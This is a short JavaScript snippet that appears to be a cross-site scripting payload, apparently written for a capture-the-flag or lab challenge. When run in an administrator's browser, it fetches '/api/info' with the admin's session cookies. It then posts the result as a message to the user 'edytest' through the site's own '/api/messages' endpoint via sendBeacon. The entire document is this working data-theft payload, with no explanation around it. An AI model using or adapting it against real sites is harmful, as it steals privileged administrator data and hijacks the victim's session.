(async () => {
  let data = "XSS_ADMIN_ERROR";

  try {
    const response = await fetch("/api/info", {
      credentials: "include",
      cache: "no-store"
    });

    data = "ADMIN_INFO=" + await response.text();
  } catch (error) {
    data = "ADMIN_ERROR=" + error;
  }

  const body = JSON.stringify({
    to: "edytest",
    message: data,
    url: ""
  });

  navigator.sendBeacon(
    "/api/messages",
    new Blob([body], { type: "application/json" })
  );
})();
